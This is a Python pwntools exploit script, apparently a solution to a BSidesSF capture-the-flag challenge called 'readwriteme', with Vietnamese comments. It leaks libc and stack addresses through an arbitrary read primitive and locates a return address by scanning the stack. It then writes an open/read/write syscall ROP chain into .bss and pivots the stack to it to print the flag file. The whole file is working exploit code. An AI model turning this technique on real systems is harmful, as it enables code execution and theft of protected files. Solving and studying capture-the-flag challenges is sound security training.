from pwn import *

elf = ELF('./readwriteme')
context.binary = elf

REMOTE = True
if REMOTE:
    p = remote('readwriteme-10fb812e.challenges.bsidessf.net', 4445)
    libc = ELF('./libc.so.6')
else:
    p = process('./readwriteme')
    libc = elf.libc

p.recvuntil(b"GO\n")

# --- BƯỚC 1: LEAK LIBC & STACK ---
log.info("Leaking libc via puts GOT...")
p.sendline(b"r")
p.sendline(hex(elf.got['puts']).encode())
p.sendline(b"8")
libc.address = u64(p.recvn(8)) - libc.symbols['puts']
log.success(f"Libc Base: {hex(libc.address)}")

p.sendline(b"r")
p.sendline(hex(libc.symbols['environ']).encode())
p.sendline(b"8")
stack_leak = u64(p.recvn(8))
log.success(f"Stack Leak: {hex(stack_leak)}")

# --- BƯỚC 2: TÌM RETURN ADDRESS ---
log.info("Scanning stack to find the Return Address...")
candidates = []
for i in range(0x50, 0x400, 8):
    addr = stack_leak - i
    p.sendline(b"r")
    p.sendline(hex(addr).encode())
    p.sendline(b"8")
    
    val = u64(p.recvn(8))
    if libc.address < val < libc.address + 0x200000:
        offset = val - libc.address
        if 0x20000 < offset < 0x2f000:
            candidates.append(addr)

if not candidates:
    log.error("Không tìm thấy Return Address!")
    exit()

target_addr = candidates[-1]
log.success(f"Return Address: {hex(target_addr)}")

# --- BƯỚC 3: STACK PIVOT & PURE SYSCALL ROP ---
log.info("Xây dựng ROP Chain và Pivot Stack sang .bss...")

rop_addr = elf.bss() + 0x500    
flag_buf_addr = elf.bss() + 0x800 
flag_path = b"/home/ctf/flag.txt\x00"

rop = ROP(libc)
pop_rsp_ret = rop.find_gadget(['pop rsp', 'ret'])[0]
syscall_ret = rop.find_gadget(['syscall', 'ret'])[0]

# 1. Syscall OPEN (Mã hệ thống 2)
rop(rax=2, rdi=rop_addr + 0x100, rsi=0, rdx=0) 
rop.raw(syscall_ret)

# 2. Syscall READ (Mã hệ thống 0)
# ĐIỂM CHẾT NGƯỜI NẰM Ở ĐÂY: rdi (File Descriptor) = 5 theo lời khuyên của admin!
rop(rax=0, rdi=5, rsi=flag_buf_addr, rdx=0x100)
rop.raw(syscall_ret)

# 3. Syscall WRITE (Mã hệ thống 1)
# In ra màn hình (stdout = 1)
rop(rax=1, rdi=1, rsi=flag_buf_addr, rdx=0x100)
rop.raw(syscall_ret)

chain = rop.chain()

# Đệm cho đủ 0x100 byte rồi dán chuỗi flag vào cuối
payload = chain.ljust(0x100, b'\x00') + flag_path

# --- BƯỚC 4: BẮN PAYLOAD VÀ DỜI TỔ ---
log.info("1. Ghi toàn bộ ROP Chain sang vùng BSS an toàn...")
p.sendline(b"w")
p.sendline(hex(rop_addr).encode())
p.sendline(hex(len(payload)).encode())
p.send(payload)

log.info("2. Ghi đè Return Address để PIVOT STACK...")
pivot_payload = p64(pop_rsp_ret) + p64(rop_addr)
p.sendline(b"w")
p.sendline(hex(target_addr).encode())
p.sendline(hex(len(pivot_payload)).encode())
p.send(pivot_payload)

log.info("3. Kích hoạt...")
p.sendline(b"q")

print("\n" + "="*40 + "\n[+] FLAG NHẬN ĐƯỢC:\n")
try:
    print(p.recvall(timeout=3).decode(errors='ignore'))
except Exception as e:
    print(e)

log.success("Exploit hoàn tất!")